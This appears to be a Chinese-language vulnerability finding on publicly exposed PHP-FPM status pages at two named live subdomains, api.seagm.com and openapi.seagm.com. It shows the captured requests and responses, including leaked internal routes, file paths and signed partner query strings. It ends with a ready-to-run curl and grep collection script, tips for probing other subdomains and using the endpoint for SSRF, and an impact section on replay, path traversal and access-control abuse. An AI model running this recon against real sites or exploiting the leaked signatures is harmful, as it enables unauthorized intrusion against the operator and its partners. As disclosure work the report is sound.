# PHP-FPM status 页非预期暴露 —— 双实例：api.seagm.com / openapi.seagm.com

同站群两个子域各自把 pm.status_path 映射在公网 /fpm-status，均无来源限制。打法完全一样，价值不同：
api.* 属「纯侦察」（路由 + 绝对路径 + 运行用户）；openapi.* 属「侦察 + 凭据素材」（request URI 带完整签名 query）。

## 实例 A：api.seagm.com（纯侦察型）

GET /fpm-status HTTP/2
Host: api.seagm.com
User-Agent: $ARTEX_UA

HTTP/2 200
content-type: text/plain;charset=UTF-8
（387B）
pool: www
process manager: static
start time: 14/Nov/2026:11:01:57 +0800
accepted conn: 6700158
listen queue: 0
max listen queue: 0
listen queue len: 0
idle processes: 199
active processes: 1
total processes: 200
max active processes: 1
max children reached: 0
slow requests: 906

---

GET /fpm-status?full HTTP/2
Host: api.seagm.com
User-Agent: $ARTEX_UA

HTTP/2 200  （89952B，200 个 pid 段）

pid: 304701
state: Idle
start time: 14/Nov/2026:11:01:57 +0800
start since: 269
requests: 41
request duration: 1420
request method: POST
request URI: /star_api/get_order_by_ids
content length: 0
user: s3agm
script: /var/www/seagm-api/web/index.php
last request cpu: 0.00
last request memory: 0

（同结构重复 200 次；其余典型 request URI：
  /open_api/trade_query
  /edm_api/*
  /bid_api/*
  /mini_store_api/*）

---

GET /fpm-status?json HTTP/2
Host: api.seagm.com

HTTP/2 200 application/json （305B）
{"pool":"www","process manager":"static","total processes":200,...}

## 实例 B：openapi.seagm.com（签名泄漏型）

# 0) 随机不存在路径做基线（证明该站对未知路径统一走应用兜底，不是通配 200）
GET /artx1651127052_17385 HTTP/2
Host: openapi.seagm.com
User-Agent: $ARTEX_UA

HTTP/2 401  （96B）
{"code":401,"msg":"Unauthorized","error_info":{"info_code":10401,"info_message":"Unauthorized"}}

# 1) 与 401 基线明确分叉 → FPM 状态页匿名可读
GET /fpm-status HTTP/2
Host: openapi.seagm.com
User-Agent: $ARTEX_UA

HTTP/2 200
content-type: text/plain;charset=UTF-8
（385B）
pool: www
process manager: static
start time: 14/Nov/2026:11:04:24 +0800
accepted conn: 4054601
slow requests: 1
idle processes: 199
total processes: 200
max active processes: 137

# 2) ?full → 107723B（二次采样 105290B），200 个 pid 段；关键不是路径而是 query string
GET /fpm-status?full HTTP/2
Host: openapi.seagm.com
User-Agent: $ARTEX_UA

pid: NNNNNN
state: Idle
request method: GET
request URI: /v1/me?uid=816396&timestamp=1795038811&signature=<REDACTED>
script: /var/www/seagm-open-api/public/index.php
user: -

（同结构 200 段，典型 request URI 形态：
  /v1/me?uid=<uid>&timestamp=<ts>&signature=<hex>
  /v1/recharge-orders?buy_amount=1&mch_order_id=C-...-F&...&uid=<uid>&...&signature=<hex>
  /v1/card-categories/1326/card-types?timestamp=<ts>&uid=<uid>&signature=<hex>
  /v1/card-orders?...&signature=<hex>）

# 3) 程序化采集（响应头 cf-cache-status: DYNAMIC，非缓存伪造）
GET /fpm-status?json HTTP/2
Host: openapi.seagm.com

HTTP/2 200 application/json （303B）
{"pool":"www","process manager":"static","start time":1794625464,"accepted conn":4054645,"total processes":200,"max active processes":137}

## 阴性对照（排除通配 / 缓存误报）

api.seagm.com：
  GET /php-fpm-status  -> 200 57B {"code":500121,"message":"API version is not supported."}（应用兜底）
  GET /status?full     -> 同上
  GET /server-status   -> 同上
  GET /nginx_status    -> 同上

openapi.seagm.com（全部 401/96B，与随机基线逐字节相同）：
  /nginx_status /stub_status /server-status /metrics /healthz /debug/vars
  /_profiler /telescope /storage/logs/laravel.log /composer.json /package.json

两站响应头均含 server: cloudflare、cf-cache-status: DYNAMIC、cache-control: no-cache,no-store。

## 判据

1. 正文出现 FPM status 固定字段：pool: / process manager: / total processes: / accepted conn:
2. ?full 中出现重复的 "pid:" 段，段内含 request method / request URI / script / user
3. 与「随机不存在路径」的基线响应明确分叉（同格式 ≠ 同状态码/同长度/同正文）→ 排除 SPA 兜底与 CDN 缓存
4. 相邻命名路径返回应用自身兜底页/401 基线，说明是独立 nginx location，不是通配

## 一键采集

H='https://<TARGET>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# 基线（先做，别省）
curl -sS --noproxy '*' -H "User-Agent: $UA" "$H/artx$(date +%s)" -w '\n%{http_code} %{size_download}\n'
# 状态页三连
curl -sS --noproxy '*' -H "User-Agent: $UA" "$H/fpm-status"       -D - -o /dev/null
curl -sS --noproxy '*' -H "User-Agent: $UA" "$H/fpm-status?full"  -o fpm_full.txt
curl -sS --noproxy '*' -H "User-Agent: $UA" "$H/fpm-status?json"  -o fpm_json.json
# 提取情报
grep -oE 'request URI: .*' fpm_full.txt | sort -u
grep -oE 'script: .*'      fpm_full.txt | sort -u
grep -oE 'user: .*'        fpm_full.txt | sort | uniq -c
# 若 request URI 带 query：按参数名归类，找签名族
grep -oE 'request URI: .*' fpm_full.txt | grep -oE '[?&][a-zA-Z_]+=' | sort | uniq -c | sort -rn

## 失败常见原因

- 路径名不同：/fpm-status /php-fpm-status /status /fpm_status /_fpm-status /fpm-ping /ping
- nginx 限定 allow 127.0.0.1：此时该路径可当作 server-side request validation 的判据性目标（回 "pool:" 即 SSRF 打通）
- 只开 ping（回 "pong"）：status_path 未配，拿不到路由情报
- 走 HTTP 代理拿到代理/边缘页造成假阴性 —— 必须 --noproxy '*'
- Cloudflare 前置 ≠ 该路径被 WAF 覆盖，不要因为看到 CF 就跳过
- 只测一个子域：同站群常多个子域重复映射，api.* 命中后 openapi./pay./admin. 逐个复测，价值形态可能不同

## 影响

只读，不直接构成 RCE。产出两类情报：
1. 侦察类（api.*）：内部 API 路由清单（/open_api/* /edm_api/* /bid_api/* /star_api/* /mini_store_api/*）→ 后续接口测绘从盲猜变定向；应用入口绝对路径 /var/www/<app>/public/index.php（或 web/index.php）→ 供 file path validation / 日志投毒 / 路径穿越定位；运行用户 / "user: -" → 权限边界与横向的用户名情报。
2. 凭据素材类（openapi.*）：request URI 的 query string 完整可见，含伙伴 uid、timestamp、signature（HMAC）与商户订单号。签名与具体 path+params+timestamp 绑定：若服务端 timestamp 窗口校验宽松、或 nonce 缺位，则存在重放/篡改金额后重签不可行但重放可行的一类风险；即便不可重放，也直接给出「签名算法参数名 + 合法 uid + 订单号」三件套，供后续订单查询面越权与参数边界验证定向。**不要未经授权实际重放**，只在报告里作为影响面证据。